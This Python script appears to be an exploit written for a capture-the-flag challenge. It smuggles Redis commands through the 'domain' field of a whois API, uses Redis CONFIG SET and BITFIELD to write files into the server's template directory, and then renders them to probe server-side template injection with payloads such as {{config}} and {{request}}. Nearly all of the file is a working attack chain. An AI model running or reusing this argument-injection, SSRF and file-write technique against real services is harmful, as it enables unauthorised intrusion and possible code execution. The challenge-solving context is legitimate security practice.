#!/usr/bin/env python3
import os
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE = os.environ.get("CHAL_BASE", "http://e8fe605d01e94475a3eb418ecd20d9420.chal2.teagod.tech:8003").rstrip("/")
OUT = Path(__file__).resolve().parent / "template_jail"
OUT.mkdir(exist_ok=True)

def api(domain, timeout=12):
    req = urllib.request.Request(
        BASE + "/api/whois",
        data=urllib.parse.urlencode({"domain": domain}).encode(),
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-template-jail-probe"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

def redis(cmd, timeout=12):
    return api(f"-h 127.0.0.1 -p 6379 {cmd}", timeout)

def render(name):
    try:
        with urllib.request.urlopen(BASE + "/render?" + urllib.parse.urlencode({"tpl": name}), timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

def write_payload(name, payload):
    initial = "a" * len(payload)
    redis("FLUSHDB")
    redis("CONFIG SET dir /app/tpl")
    st, out = redis(f"CONFIG SET dbfilename {name}.tpl")
    if st != 200:
        return st, out
    st, out = redis(f"SET {name} {initial}")
    if st != 200:
        return st, out
    parts = ["BITFIELD", name]
    for i, b in enumerate(payload.encode()):
        parts += ["SET", "u8", str(i * 8), str(b)]
    st, out = redis(" ".join(parts), timeout=20)
    if st != 200:
        return st, out
    return redis("SAVE")

payloads = {
    "pnum": "{{7}}",
    "pquote": "{{'x'}}",
    "pdquote": '{{"x"}}',
    "pslash": "{{'/flag'}}",
    "punder": "{{_}}",
    "pback": "{{'\\x5f'}}",
    "pattr": "{{()|attr('class')}}",
    "pconf": "{{config}}",
    "preq": "{{request}}",
    "pjoin": "{{['x']|join}}",
}

lines = []
for name, payload in payloads.items():
    st, out = write_payload(name, payload)
    lines.append(f"### write {name} {payload!r}\n{st}\n{out[:500]}\n")
    st, body = render(name)
    (OUT / f"{name}.body").write_text(body, errors="replace")
    lines.append(f"render {st}\n{body[:2000]}\n")

(OUT / "summary.txt").write_text("\n".join(lines), errors="replace")
print((OUT / "summary.txt").read_text())
